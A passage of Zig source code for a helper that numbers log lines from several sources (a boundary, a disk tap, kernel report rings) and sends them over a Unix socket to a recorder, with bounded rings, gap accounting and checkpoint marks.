//! A managed computer's lines for the record (`sources-number-their-lines-v2`,
//! `lines-bypass-the-core`): the helper sends them to the engine's recorder on
//! `{data}/run/record.sock`, apart from the engine's core.
//!
//! Three sources of the helper number their lines, each in counts of its own:
//!
//! - **the boundary** (`outside_fact: boundary`): every line `boundary.record.Record` writes,
//!   after its last search for the values of secrets, read again as the record's kinds
//!   (`boundaryLine`);
//! - **the disk tap** (`outside_fact: disk_tap`): each file fact the journal's observer gives, as
//!   `file_change`, and each gap it gives as `disk_gap` (`fileChange`, `diskGap`);
//! - **Ravine's kernel** (`inside_report: kernel_ring`): each record of the report rings, as
//!   `process`, `file` or `connection` (`kernelLine`). These are reports: the recorder marks
//!   them so.
//!
//! A source never waits for the engine. Each keeps the lines not yet acknowledged in a bounded
//! ring (`Numbered`). A line that finds the ring full is dropped and keeps its number, so the
//! recorder writes an exact gap for it (`record-under-a-flood`): no line is lost unsaid, and none
//! already kept is pushed out for a newer one. A quarter of each ring is kept for the lines a
//! flood of others must not crowd out (`Class.kept`): the boundary's decisions, its model traffic
//! and the requests it routed to a reading map, the disk tap's gaps, and the kernel's process
//! lifecycle, which the runs are built from. The boundary, whose decisions they are, and the disk
//! tap, which may be told of thousands of files at once, have the largest rings.
//!
//! The link (`Link`) runs on a thread of its own. It says hello for each source, sends the lines
//! from the number after the last the recorder holds, forgets what it acknowledges, sends the last
//! number as a heartbeat when it has nothing new to say, and ends each count with its final number
//! when the helper stops. A recorder that is not there (a helper run with no engine) or that went
//! away is tried again: a count the recorder still holds is taken up where it stopped, and one it
//! does not hold is opened anew, its lines numbered again from 1.
//!
//! These lines come to the record by another road than the line of the checkpoint that holds what
//! they say, which the engine writes once the helper answered. So each names the checkpoint that
//! what it says came after (`since`), and in each source's count a line of its own, the mark of a
//! moment (`moment_control`), goes in before the first line after a checkpoint's moment: a reader
//! puts each line under the checkpoint it belongs to wherever it is, and knows by the mark that
//! every line of that source from before the moment has come. One step makes a moment known to all
//! the sources, under the link's lock (`Link.diskAt`), so what a program did after another thing
//! never names an earlier checkpoint than that.
//!
//! What the kernel says is read out of its rings later than it was said. So the same step reads
//! where the rings stand, a report belongs before the moment when its place in its ring does, and
//! the kernel's mark waits until the rings were read up to there (`Link.ringsRead`), or until
//! `Options.moment_wait_ms` has passed: a guest that never finishes a report holds up no receipt.
//! Such a mark says that reports from before the moment may still come (`unread`).
//!
//! What the matcher decides of each fact is an opinion, kept apart from the record
//! (`opinion-stored-apart`): `Opinions` appends it to `{computer}/opinions.jsonl`, outside
//! `{data}/record/`.
//!
//! On the link, little-endian, every frame either way starts with its length (the bytes after
//! it), the computer, and the source's origin: `0` for an outside fact and `1` for an inside
//! report, then its place in the recorder's list of such sources. A frame to the recorder then
//! holds one frame of `recorder.counts` (hello, line, heartbeat or end); a frame from it, one
//! answer of fixed size (`Reply`).

const std = @import("std");
const io = @import("io");
const daemon = @import("helper_daemon");
const storage = @import("storage");
const adapters = @import("helper_adapters");
const matcher_mod = @import("matcher");

const c = std.c;
const sys = io.sys;
const socket = io.socket;
const observer = storage.observer;
const ring_drain = daemon.ring_drain;
const ring_matcher = adapters.ring_matcher;
const types = matcher_mod.types;

pub const Fd = sys.Fd;

/// The helper's sources that number their lines.
pub const Stream = enum { boundary, disk_tap, kernel_ring, program_account };
pub const stream_count = 4;

fn indexOf(s: Stream) usize {
    return switch (s) {
        .boundary => 0,
        .disk_tap => 1,
        .kernel_ring => 2,
        .program_account => 3,
    };
}

fn streamAt(i: usize) Stream {
    return switch (i) {
        0 => .boundary,
        1 => .disk_tap,
        2 => .kernel_ring,
        else => .program_account,
    };
}

/// A source's origin on the link: an outside fact (0) or an inside report (1), and its place in
/// the recorder's list of such sources (`recorder.Source.Outside`, `recorder.Source.Inside`).
pub fn originOf(s: Stream) [2]u8 {
    return switch (s) {
        .boundary => .{ 0, 0 },
        .disk_tap => .{ 0, 1 },
        .kernel_ring => .{ 1, 0 },
        .program_account => .{ 1, 2 },
    };
}

fn streamOf(kind: u8, tag: u8) ?Stream {
    return switch (kind) {
        0 => switch (tag) {
            0 => .boundary,
            1 => .disk_tap,
            else => null,
        },
        1 => switch (tag) {
            0 => .kernel_ring,
            2 => .program_account,
            else => null,
        },
        else => null,
    };
}

/// The version of the helper's sources, which the recorder's mark of each count names.
pub const source_version: u32 = 1;
/// The version of the helper's sources whose lines name the checkpoint they came after, and whose
/// counts hold the marks of moments (`Options.moments`).
pub const moments_version: u32 = 2;
/// What the mark of a moment says it is, in the field `control` of a `control` line.
pub const moment_control = "checkpoint_moment";
/// A frame's length, its computer and its origin.
pub const envelope_size = 4 + 8 + 2;
/// The bytes of an answer after its length: computer, origin, what, and three numbers.
pub const reply_body_size = 8 + 2 + 1 + 24;
pub const reply_size = 4 + reply_body_size;
/// The longest line a source gives: its kind and fields.
pub const line_max = 16 * 1024;
/// The most bytes the checkpoint a line came after takes in it (`Link.withSince`).
const since_max = ",\"since\":18446744073709551615".len;
/// The longest line a source keeps: no line is too long for want of room to name its checkpoint.
const kept_line_max = line_max + since_max;
/// The longest frame the link sends: one line.
const frame_max = envelope_size + 1 + 8 + 8 + kept_line_max;

/// What the recorder answers a source (`recorder.counts.Reply`).
pub const Reply = struct {
    stream: Stream,
    what: union(enum) {
        welcome: struct { count: u64, last_held: u64, process: u64 },
        ack: struct { count: u64, last: u64 },
        ended: struct { count: u64, last: u64 },
        stale: struct { count: u64 },
    },
};

/// Reads one answer for `computer`; null when it is not one.
pub fn decodeReply(bytes: *const [reply_size]u8, computer: u64) ?Reply {
    if (std.mem.readInt(u32, bytes[0..4], .little) != reply_body_size) return null;
    if (std.mem.readInt(u64, bytes[4..12], .little) != computer) return null;
    const stream = streamOf(bytes[12], bytes[13]) orelse return null;
    const a = std.mem.readInt(u64, bytes[15..23], .little);
    const b = std.mem.readInt(u64, bytes[23..31], .little);
    const d = std.mem.readInt(u64, bytes[31..39], .little);
    return switch (bytes[14]) {
        1 => .{ .stream = stream, .what = .{ .welcome = .{ .count = a, .last_held = b, .process = d } } },
        2 => .{ .stream = stream, .what = .{ .ack = .{ .count = a, .last = b } } },
        3 => .{ .stream = stream, .what = .{ .ended = .{ .count = a, .last = b } } },
        4 => .{ .stream = stream, .what = .{ .stale = .{ .count = a } } },
        else => null,
    };
}

// ---------------------------------------------------------------------------------------------
// The lines a source keeps until the recorder holds them
// ---------------------------------------------------------------------------------------------

/// One source's lines, numbered, kept until acknowledged: a ring of bytes and a ring of entries,
/// both of fixed size. Not locked: `Link` holds its lock around it.
pub const Numbered = struct {
    bytes: []u8,
    entries: []Entry,
    head: usize = 0,
    len: usize = 0,
    /// No line kept before this one is still to send: where `firstUnsent` starts to look.
    unsent_at: usize = 0,
    /// Where the oldest line kept starts, and where the next goes, counted from the start: the
    /// place in `bytes` is the rest after dividing by its length.
    byte_lo: u64 = 0,
    byte_hi: u64 = 0,
    /// The number the next line gets.
    next_n: u64 = 1,
    /// The count the recorder gave, once it welcomed this source.
    count: ?u64 = null,
    /// Whether the recorder welcomed this source on the link as it is now.
    welcomed: bool = false,
    /// The last number sent on the link as it is now, a line or a heartbeat.
    sent: u64 = 0,
    acked: u64 = 0,
    /// The lines of the counts lost before this one: a line's place in all this source gave is that
    /// and its number, and stays its own when the number changes.
    before: u64 = 0,
    /// The place of the last line kept: one dropped takes a place too, and none is written there.
    kept_place: u64 = 0,
    /// The last count whose end was sent.
    end_of: ?u64 = null,
    /// A hello is owed: the link is new, or the recorder no longer holds the count.
    hello_owed: bool = true,
    end_sent: bool = false,
    ended: bool = false,
    /// When the last frame of this source was sent.
    last_frame_ns: u64 = 0,
    /// The ordinary lines kept, and their bytes.
    ordinary_len: usize = 0,
    ordinary_bytes: u64 = 0,
    /// Lines given numbers, and those dropped for want of room.
    numbered: u64 = 0,
    dropped: u64 = 0,

    pub const Entry = struct { n: u64, off: u64, len: u32, class: Class };
    /// Whether a line may take the room kept: `ordinary` lines never take more than three
    /// quarters of the ring, so a flood of them leaves a quarter for the `kept` ones; a `kept`
    /// line takes any room free, and an ordinary one any room free within its three quarters.
    pub const Class = enum { ordinary, kept };

    pub fn init(gpa: std.mem.Allocator, bytes_max: usize, entries_max: usize) error{OutOfMemory}!Numbered {
        // 11 MiB for the four sources: only what lines reached takes memory.
        const bytes = try sys.allocUnwritten(gpa, u8, bytes_max);
        errdefer sys.freeUnwritten(gpa, bytes);
        return .{ .bytes = bytes, .entries = try sys.allocUnwritten(gpa, Entry, entries_max) };
    }

    pub fn deinit(self: *Numbered, gpa: std.mem.Allocator) void {
        // The rest was never written.
        std.crypto.secureZero(u8, self.bytes[0..@intCast(@min(self.byte_hi, self.bytes.len))]);
        sys.freeUnwritten(gpa, self.bytes);
        sys.freeUnwritten(gpa, self.entries);
    }

    /// Gives the next number to the line `kind` and `fields`, and keeps it; dropped, its number
    /// still taken, when it does not fit.
    pub fn put(self: *Numbered, kind: []const u8, fields: []const u8) void {
        self.putAs(kind, fields, .ordinary);
    }

    /// As `put`; a line `kept` may also take the room kept for such lines.
    pub fn putAs(self: *Numbered, kind: []const u8, fields: []const u8, class: Class) void {
        const n = self.next_n;
        self.next_n += 1;
        self.numbered += 1;
        const off = self.placeOf(kind, fields, class) orelse {
            self.dropped += 1;
            return;
        };
        const len = 1 + kind.len + fields.len;
        const cap: u64 = self.bytes.len;
        const dst = self.bytes[@intCast(off % cap)..][0..len];
        dst[0] = @intCast(kind.len);
        @memcpy(dst[1..][0..kind.len], kind);
        @memcpy(dst[1 + kind.len ..], fields);
        self.entries[(self.head + self.len) % self.entries.len] = .{ .n = n, .off = off, .len = @intCast(len), .class = class };
        self.len += 1;
        self.kept_place = self.before + n;
        self.byte_hi = off + len;
        switch (class) {
            .ordinary => {
                self.ordinary_len += 1;
                self.ordinary_bytes += len;
            },
            .kept => {},
        }
    }

    /// Where a line of `kind` and `fields` would go, counted as `byte_hi`; null when it does not
    /// fit.
    fn placeOf(self: *const Numbered, kind: []const u8, fields: []const u8, class: Class) ?u64 {
        if (kind.len == 0 or kind.len > 64 or 1 + kind.len + fields.len > kept_line_max or self.len == self.entries.len) return null;
        const len = 1 + kind.len + fields.len;
        const cap: u64 = self.bytes.len;
        switch (class) {
            .ordinary => if (self.ordinary_len >= self.entries.len - self.entries.len / 4 or self.ordinary_bytes + len > cap - cap / 4) return null,
            .kept => {},
        }
        const pos = self.byte_hi % cap;
        const pad: u64 = if (pos + len > cap) cap - pos else 0;
        const used = self.byte_hi + pad + len - self.byte_lo;
        if (used > cap) return null;
        // The bytes a wrap leaves unused count as taken: an ordinary line leaves the kept quarter
        // free whatever padding it costs.
        switch (class) {
            .ordinary => if (cap - used < cap / 4) return null,
            .kept => {},
        }
        return self.byte_hi + pad;
    }

    /// `k` numbers taken by lines the source could not give: the recorder writes them as a gap.
    pub fn skip(self: *Numbered, k: u64) void {
        self.next_n += k;
        self.numbered += k;
        self.dropped += k;
    }

    fn at(self: *const Numbered, i: usize) *const Entry {
        return &self.entries[(self.head + i) % self.entries.len];
    }

    fn body(self: *const Numbered, e: *const Entry) []const u8 {
        return self.bytes[@intCast(e.off % self.bytes.len)..][0..e.len];
    }

    /// Lets go of every line up to `upto`: the recorder holds them.
    fn forget(self: *Numbered, upto: u64) void {
        while (self.len > 0 and self.at(0).n <= upto) {
            const e = self.at(0);
            std.crypto.secureZero(u8, self.bytes[@intCast(e.off % self.bytes.len)..][0..e.len]);
            switch (e.class) {
                .ordinary => {
                    self.ordinary_len -= 1;
                    self.ordinary_bytes -= e.len;
                },
                .kept => {},
            }
            self.head = (self.head + 1) % self.entries.len;
            self.len -= 1;
            self.unsent_at -|= 1;
        }
        self.byte_lo = if (self.len > 0) self.at(0).off else self.byte_hi;
    }

    /// The count was lost: the lines kept are numbered again from 1 for the next count, their
    /// order and the numbers dropped between them kept.
    fn renumber(self: *Numbered) void {
        const base = self.acked;
        for (0..self.len) |i| self.entries[(self.head + i) % self.entries.len].n -= base;
        self.next_n -= base;
        self.before += base;
        self.acked = 0;
        self.sent = 0;
        self.unsent_at = 0;
    }

    /// The place of the line that gets the next number.
    fn nextPlace(self: *const Numbered) u64 {
        return self.before + self.next_n;
    }

    /// `place` when a line was kept there last, else 0, which is no line's: the line was dropped.
    fn keptAt(self: *const Numbered, place: u64) u64 {
        return if (self.kept_place == place) place else 0;
    }

    /// What the record calls the line at `place` now: its number, and the count that number is of,
    /// null while the recorder has given this source none. Null for a line of a count that was lost
    /// since, and for one kept from it until the next count has its name: no number says which line
    /// that is.
    pub fn lineAt(self: *const Numbered, place: u64) ?Line {
        if (place <= self.before) return null;
        if (self.before > 0 and self.count == null) return null;
        return .{ .count = self.count, .n = place - self.before };
    }

    pub const Line = struct { count: ?u64, n: u64 };

    /// The first line kept that was not sent yet.
    fn firstUnsent(self: *const Numbered) ?usize {
        var i = @min(self.unsent_at, self.len);
        while (i < self.len) : (i += 1) {
            if (self.at(i).n > self.sent) return i;
        }
        return null;
    }

    /// Takes in one answer of the recorder for this source, from a process of id `process`.
    pub fn answer(self: *Numbered, r: Reply, process: u64) void {
        switch (r.what) {
            .welcome => |w| {
                // A welcome for another process never gives this one its count.
                if (w.process != process) return;
                const same = if (self.count) |cur| cur == w.count else false;
                if (!same and self.count != null) self.renumber();
                self.count = w.count;
                if (w.last_held >= self.next_n) self.next_n = w.last_held + 1;
                self.forget(w.last_held);
                self.sent = w.last_held;
                self.acked = w.last_held;
                self.unsent_at = 0;
                self.welcomed = true;
                self.hello_owed = false;
            },
            .ack => |a| {
                const cur = self.count orelse return;
                if (cur != a.count) return;
                self.forget(a.last);
                self.acked = @max(self.acked, a.last);
            },
            .ended => |e| {
                const cur = self.count orelse return;
                if (cur != e.count) return;
                self.forget(e.last);
                self.ended = true;
            },
            .stale => |s| {
                const cur = self.count orelse return;
                if (cur != s.count) return;
                // Its end was sent and every line of it was taken: the count is over, and at most
                // the numbers dropped after the last line were left to say. The recorder said them
                // with the end, or a gap of unknown size without it: never twice, in a count more.
                if (self.end_of == cur and self.len == 0) {
                    self.ended = true;
                    self.hello_owed = false;
                    return;
                }
                // The recorder no longer holds the count: a new one is asked for, and the lines
                // kept are sent in it.
                self.welcomed = false;
                self.hello_owed = true;
                self.count = null;
                self.end_sent = false;
                self.renumber();
            },
        }
    }
};

// ---------------------------------------------------------------------------------------------
// Frames
// ---------------------------------------------------------------------------------------------

const Out = struct {
    buf: []u8,
    len: usize = 0,
    pos: usize = 0,

    fn room(o: *const Out) usize {
        return o.buf.len - o.len;
    }

    fn compact(o: *Out) void {
        if (o.pos == 0) return;
        std.mem.copyForwards(u8, o.buf[0 .. o.len - o.pos], o.buf[o.pos..o.len]);
        o.len -= o.pos;
        o.pos = 0;
    }

    fn int(o: *Out, comptime T: type, v: T) void {
        std.mem.writeInt(T, o.buf[o.len..][0..@sizeOf(T)], v, .little);
        o.len += @sizeOf(T);
    }

    fn bytes(o: *Out, b: []const u8) void {
        @memcpy(o.buf[o.len..][0..b.len], b);
        o.len += b.len;
    }

    fn envelope(o: *Out, computer: u64, s: Stream, frame_len: usize) void {
        const origin = originOf(s);
        o.int(u32, @intCast(8 + 2 + frame_len));
        o.int(u64, computer);
        o.bytes(&origin);
    }
};

// ---------------------------------------------------------------------------------------------
// The link to the recorder
// ---------------------------------------------------------------------------------------------

pub const Options = struct {
    /// The bytes and lines each source keeps until the recorder holds them; the boundary's
    /// decisions have room of their own, four times as large, and so has the disk tap: one write of
    /// the guest's may hold the changes of thousands of files, told with no time to send any.
    bytes_max: usize = 1 << 20,
    entries_max: usize = 4096,
    boundary_scale: usize = 4,
    disk_scale: usize = 4,
    /// How long a source with nothing new waits before it says its last number again.
    heartbeat_ms: u32 = 10_000,
    /// How long the link waits before it tries the recorder again.
    retry_ms: u32 = 500,
    /// How long a stop waits for the recorder to take the last lines and end each count.
    end_wait_ms: u32 = 3_000,
    /// The link is told where the disk is (`Link.diskAt`), and each count says so.
    moments: bool = false,
    /// How long after a moment the kernel's mark waits for the reports from before it.
    moment_wait_ms: u32 = 2_000,
    planted: Planted = .{},
};

/// The rules of the moments, each left out where true, for a test to show that its checks catch it.
/// Never set in the helper.
pub const Planted = struct {
    /// A report names the checkpoint that was newest when it was read.
    report_named_when_read: bool = false,
    /// The kernel's rings are looked at when they are next read, not in the step of the moment.
    rings_looked_at_late: bool = false,
    /// The kernel's mark waits for no report.
    mark_waits_for_none: bool = false,
    /// What the kernel dropped before a moment is said only by its next report.
    drops_after_the_mark: bool = false,
    /// A mark behind a line from after its moment does not say so.
    late_unsaid: bool = false,
    /// A mark still to come is put in though something from after a later moment came before it.
    marks_each_put_in: bool = false,
    /// A moment is over once its mark is in, though reports from before it are still to be read.
    forced_mark_ends_moment: bool = false,
};

/// A checkpoint's moment, as the kernel's stream keeps it until its reports are read.
const Moment = struct {
    /// The checkpoint.
    id: u64,
    /// By ring, the place of the first report after it, and how many the kernel had dropped since the
    /// last one before it.
    at: [ring_drain.rings]u32 = @splat(0),
    drops: [ring_drain.rings]u32 = @splat(0),
    told_ns: u64 = 0,
    /// `at` was held against what a ring holds.
    checked: bool = false,
    /// `at` is still to be read (`Planted.rings_looked_at_late`).
    unread: bool = false,
    /// Every report from before it was read, or none will be.
    passed: bool = false,
    /// A line from after it took a number before its mark.
    late: bool = false,
    /// Its mark waits for no report, and goes in once there is room; and it is in, itself or as a
    /// later one.
    due: bool = false,
    in: bool = false,

    /// The mark of `m` stands for that of `earlier`, not in yet: a gap ends at the first mark after
    /// it, so none may come between what `m` is late for and the mark of `m`.
    fn standsFor(m: *Moment, earlier: *Moment) void {
        earlier.in = true;
        m.late = true;
        m.told_ns = @min(m.told_ns, earlier.told_ns);
    }

    /// Whether the place `seq` of ring `ring` comes after it.
    fn before(m: *const Moment, ring: usize, seq: u64) bool {
        return reached(m.at[ring], seq);
    }

    /// Whether `seq`, a place counted past 32 bits, is `at` or past it. A ring holds 2^31 records at
    /// most, so two places of one that are both of now are never further apart.
    fn reached(at: u32, seq: u64) bool {
        return @as(u32, @truncate(seq)) -% at < 1 << 31;
    }
};

/// The most moments the kernel's stream keeps at once.
const moments_max = 16;

/// Callback invoked when the boundary recorded a connection fact (`host_reached`), so the helper
/// feeds `Matcher.connection(...)` (`B15`): once the record's lock is let go, with the fact to be
/// had from `Link.nextConnection`.
pub const ConnHook = struct {
    ctx: *anyopaque,
    on_conn: *const fn (ctx: *anyopaque) void,
};

/// A connection the boundary recorded, and the number of its line.
pub const ConnEvent = struct { conn: types.Connection, line_n: u64 };

pub const Link = struct {
    gpa: std.mem.Allocator,
    computer: u64,
    /// Who asks for the counts: one id for this process, never 0.
    process: u64,
    opts: Options,
    path_buf: sys.PathBuf = @splat(0),
    path_len: usize = 0,
    mutex: sys.Mutex = .{},
    streams: [stream_count]Numbered,
    wake: sys.Wake,
    /// `wake` was signalled since the link's thread last looked: a burst of lines signals it once.
    wake_armed: std.atomic.Value(bool) = .init(false),
    stopping: std.atomic.Value(bool) = .init(false),
    thread: ?std.Thread = null,
    fd: Fd = -1,
    out: Out,
    in_buf: [reply_size]u8 = @splat(0),
    in_len: usize = 0,
    next_try_ns: u64 = 0,
    last_ns: u64 = 0,
    /// Where a line's fields are read and made, under the lock.
    scratch: []u8,
    fields_buf: []u8,
    /// Optional matcher connection feed (`B15`); set before the machine runs.
    conn_hook: ?ConnHook = null,
    /// The connections recorded that the matcher has not heard, in the order of their lines, from
    /// `conns_at` on. Under `mutex`.
    conns: std.ArrayList(ConnEvent) = .empty,
    conns_at: usize = 0,
    /// Those that found no memory to wait in: the matcher never hears them.
    conns_lost: u64 = 0,
    /// The newest checkpoint what happens now comes after, 0 for none; null until told.
    disk_at: ?u64 = null,
    /// Whether each source's lines hold the mark of `disk_at`: `late` when it found no room, so that
    /// lines after the moment may have been dropped before it. The kernel's are in `moments`.
    marks: [stream_count]enum { in, owed, late } = @splat(.in),
    /// Nothing reads the disk's changes: said after each mark, so in the span of each checkpoint.
    disk_unread: bool = false,
    /// Nothing reads the kernel's reports: the same.
    kernel_unread: bool = false,
    /// The kernel's report rings, while something reads them; and whether the guest's kernel laid
    /// them out.
    rings: ?ring_drain.Region = null,
    rings_laid_out: bool = false,
    /// How far they were read last.
    rings_read: ?RingsRead = null,
    /// The moments whose reports are not all read, or whose mark is not in, oldest first; and the
    /// checkpoint a report from before all of them came after, while that is known.
    moments: [moments_max]Moment = undefined,
    moments_len: usize = 0,
    kernel_base: ?u64 = null,
    kernel_base_known: bool = true,
    /// By ring, how many lost reports were said before a mark: the next record says them again.
    kernel_told: [ring_drain.rings]u64 = @splat(0),
    /// The place of the line the last record of the rings took, 0 for none.
    kernel_line: u64 = 0,
    /// The last awake time read under the lock.
    moment_ns: u64 = 0,
    // For the helper's own counters and the tests.
    connects: u64 = 0,
    replies: u64 = 0,

    pub fn create(gpa: std.mem.Allocator, data: []const u8, computer: u64, opts: Options) error{ OutOfMemory, NameTooLong, NoWake, EntropyFailed }!*Link {
        const l = try gpa.create(Link);
        errdefer gpa.destroy(l);
        var id: [8]u8 = undefined;
        sys.randomBytes(&id) catch return error.EntropyFailed;
        l.* = .{
            .gpa = gpa,
            .computer = computer,
            .process = std.mem.readInt(u64, &id, .little) | 1,
            .opts = opts,
            .streams = undefined,
            .wake = undefined,
            .out = .{ .buf = &.{} },
            .scratch = &.{},
            .fields_buf = &.{},
        };
        const p = sys.pathZ(&l.path_buf, "{s}/run/record.sock", .{data}) catch return error.NameTooLong;
        if (p.len > socket.path_len_max) return error.NameTooLong;
        l.path_len = p.len;
        var made: usize = 0;
        errdefer for (l.streams[0..made]) |*s| s.deinit(gpa);
        for (&l.streams, 0..) |*s, i| {
            const scale: usize = switch (streamAt(i)) {
                .boundary => opts.boundary_scale,
                .disk_tap => opts.disk_scale,
                .kernel_ring, .program_account => 1,
            };
            s.* = try Numbered.init(gpa, scale * opts.bytes_max, scale * opts.entries_max);
            made += 1;
        }
        l.out = .{ .buf = try gpa.alloc(u8, 4 * frame_max) };
        errdefer gpa.free(l.out.buf);
        l.scratch = try gpa.alloc(u8, 8 * line_max);
        errdefer gpa.free(l.scratch);
        l.fields_buf = try gpa.alloc(u8, kept_line_max);
        errdefer gpa.free(l.fields_buf);
        l.wake = sys.Wake.init() catch return error.NoWake;
        return l;
    }

    pub fn path(l: *const Link) [:0]const u8 {
        return l.path_buf[0..l.path_len :0];
    }

    pub fn start(l: *Link) error{ThreadFailed}!void {
        l.thread = std.Thread.spawn(.{}, loop, .{l}) catch return error.ThreadFailed;
    }

    /// Ends every count with its final number, once the recorder took the lines before it or
    /// the wait ran out, closes the link and frees it.
    pub fn destroy(l: *Link) void {
        l.stopping.store(true, .release);
        l.wake.signal();
        if (l.thread) |t| t.join();
        l.thread = null;
        l.disconnect();
        for (&l.streams) |*s| s.deinit(l.gpa);
        l.conns.deinit(l.gpa);
        std.crypto.secureZero(u8, l.scratch);
        std.crypto.secureZero(u8, l.fields_buf);
        std.crypto.secureZero(u8, l.out.buf);
        l.gpa.free(l.scratch);
        l.gpa.free(l.fields_buf);
        l.gpa.free(l.out.buf);
        l.wake.deinit();
        l.gpa.destroy(l);
    }

    fn notify(l: *Link) void {
        if (!l.wake_armed.swap(true, .acq_rel)) l.wake.signal();
    }

    /// One line of source `s`, as it is, whatever the recorder's state: kept, or dropped with its
    /// number.
    pub fn put(l: *Link, s: Stream, kind: []const u8, fields: []const u8) void {
        {
            l.mutex.lock();
            defer l.mutex.unlock();
            l.mark(s);
            l.streams[indexOf(s)].put(kind, fields);
        }
        l.notify();
    }

    /// `k` lines of source `s` lost before the helper could give them.
    pub fn skip(l: *Link, s: Stream, k: u64) void {
        if (k == 0) return;
        {
            l.mutex.lock();
            defer l.mutex.unlock();
            l.mark(s);
            l.streams[indexOf(s)].skip(k);
        }
        l.notify();
    }

    /// A copy of what source `s` holds now, for counters and tests.
    pub fn snapshot(l: *Link, s: Stream) Numbered {
        l.mutex.lock();
        defer l.mutex.unlock();
        return l.streams[indexOf(s)];
    }

    // --- The sources.

    /// What `boundary.record.Record` calls with each line, under its lock: it never waits.
    pub fn boundaryHook(l: *Link) LineHook {
        return .{ .ctx = l, .line_fn = onBoundaryLine, .after_fn = afterBoundaryLine };
    }

    fn onBoundaryLine(ctx: *anyopaque, text: []const u8) void {
        const l: *Link = @ptrCast(@alignCast(ctx));
        var conn_event: ?ConnEvent = null;
        l.mutex.lock();
        const kept = l.boundaryLocked(text, &conn_event);
        if (conn_event) |ev| if (l.conn_hook != null) l.conns.append(l.gpa, ev) catch {
            l.conns_lost += 1;
        };
        l.mutex.unlock();
        if (kept) l.notify();
    }

    fn afterBoundaryLine(ctx: *anyopaque) void {
        const l: *Link = @ptrCast(@alignCast(ctx));
        l.mutex.lock();
        const hook = if (l.conns.items.len > 0) l.conn_hook else null;
        l.mutex.unlock();
        if (hook) |h| h.on_conn(h.ctx);
    }

    /// How many connections wait for the matcher.
    pub fn connectionsWaiting(l: *Link) usize {
        l.mutex.lock();
        defer l.mutex.unlock();
        return l.conns.items.len - l.conns_at;
    }

    /// The next connection for the matcher, in the order of their lines.
    pub fn nextConnection(l: *Link) ?ConnEvent {
        l.mutex.lock();
        defer l.mutex.unlock();
        if (l.conns_at == l.conns.items.len) return null;
        const ev = l.conns.items[l.conns_at];
        l.conns_at += 1;
        if (l.conns_at == l.conns.items.len) {
            l.conns.clearRetainingCapacity();
            l.conns_at = 0;
        }
        return ev;
    }

    fn boundaryLocked(l: *Link, text: []const u8, conn_out: *?ConnEvent) bool {
        var kind_buf: [64]u8 = undefined;
        const m = boundaryLine(l.scratch, l.lineBuf(), &kind_buf, text) orelse {
            l.mark(.boundary);
            l.streams[indexOf(.boundary)].skip(1);
            return true;
        };
        // The mark first: it takes a place of its own.
        const fields = l.withSince(m.fields, l.disk_at);
        if (m.is_report) {
            l.mark(.program_account);
            l.streams[indexOf(.program_account)].putAs(m.kind, fields, .ordinary);
        } else {
            l.mark(.boundary);
            const line_n = l.streams[indexOf(.boundary)].nextPlace();
            l.streams[indexOf(.boundary)].putAs(m.kind, fields, m.class);
            if (m.connection) |conn| conn_out.* = .{ .conn = conn, .line_n = l.streams[indexOf(.boundary)].keptAt(line_n) };
        }
        return true;
    }

    /// What happens from now on comes after checkpoint `since`, the newest the store holds. Told with
    /// each change of the disk, under the store's lock, which a moment takes too, and at each
    /// moment: whichever comes first puts the marks in, before every line of what comes after it, and
    /// sees where the kernel's rings stand.
    pub fn diskAt(l: *Link, since: u64) void {
        {
            l.mutex.lock();
            defer l.mutex.unlock();
            if (l.disk_at) |at| if (since <= at) return;
            l.disk_at = since;
            for ([_]Stream{ .boundary, .disk_tap, .program_account }) |s| {
                l.marks[indexOf(s)] = .owed;
                l.mark(s);
            }
            l.kernelMoment(since);
        }
        l.notify();
    }

    /// Puts the marks source `s` owes among its lines, once there is room: under the lock, and before
    /// every line of it. A mark with no room takes no number, for nothing is missing by it.
    pub fn mark(l: *Link, s: Stream) void {
        switch (s) {
            .kernel_ring => return l.kernelMarks(),
            .boundary, .disk_tap, .program_account => {},
        }
        const state = &l.marks[indexOf(s)];
        const late = switch (state.*) {
            .in => return,
            .owed => false,
            .late => true,
        };
        const since = l.disk_at orelse return;
        if (!l.putMark(s, since, late, false)) {
            state.* = .late;
            return;
        }
        state.* = .in;
        switch (s) {
            .disk_tap => if (l.disk_unread) l.ownGap(@tagName(observer.GapReason.journal)),
            .boundary, .kernel_ring, .program_account => {},
        }
    }

    /// The mark of checkpoint `since` among the lines of source `s`; false with no room for it.
    /// `unread`: lines from before the moment may still come after it.
    fn putMark(l: *Link, s: Stream, since: u64, late: bool, unread: bool) bool {
        var buf: [96]u8 = undefined;
        const says = late and !l.opts.planted.late_unsaid;
        const fields = std.fmt.bufPrint(&buf, "{{\"control\":\"" ++ moment_control ++ "\",\"since\":{d}{s}{s}}}", .{ since, if (says) ",\"late\":true" else "", if (unread) ",\"unread\":true" else "" }) catch |err| switch (err) {
            // A number of 64 bits fits: with none that did, the mark would stay owed.
            error.NoSpaceLeft => return false,
        };
        const stream = &l.streams[indexOf(s)];
        if (stream.placeOf("control", fields, .kept) == null) return false;
        stream.putAs("control", fields, .kept);
        return true;
    }

    // --- The moments of the kernel's reports.

    /// The rings `region` hold what the guest's kernel reports from now on, and something reads them
    /// (`ringsRead`); null once nothing does. `region` stays until then.
    pub fn readsRings(l: *Link, region: ?ring_drain.Region) void {
        l.setRings(region, false);
    }

    /// The rings were unmapped while they were read, and nothing looks at them again: how many reports
    /// were left in them is not known, and one is said missing.
    pub fn ringsUnmapped(l: *Link) void {
        l.setRings(null, true);
    }

    fn setRings(l: *Link, region: ?ring_drain.Region, unmapped: bool) void {
        {
            l.mutex.lock();
            defer l.mutex.unlock();
            if (region == null) l.sayUnread(unmapped);
            l.rings = region;
            l.rings_laid_out = false;
            l.rings_read = null;
            if (region == null) {
                // What was not read of them never will be. Some of it may be of after the newest
                // moment, and a gap ends at the first mark after it: one mark goes in for all that wait.
                const moments = l.moments[0..l.moments_len];
                for (moments, 0..) |*m, i| {
                    m.passed = true;
                    if (i + 1 < moments.len) {
                        if (!m.in) moments[i + 1].standsFor(m);
                    } else if (!m.in and !m.due) l.markDue(i, true, null);
                }
                l.kernelMarks();
            }
        }
        l.notify();
    }

    /// Nothing reads the rings again: a gap for what lies in them unread, for what was passed over
    /// since the last record handed on, and for what the kernel dropped since its last report, which
    /// only a next one would have said. A place unread may be a piece of a report: the gap may be wider
    /// than what was lost, never narrower, but for rings `unmapped`, which are not looked at. Under the
    /// lock.
    fn sayUnread(l: *Link, unmapped: bool) void {
        const region = l.rings orelse return;
        if (unmapped) l.streams[indexOf(.kernel_ring)].skip(1);
        const read = l.rings_read orelse return;
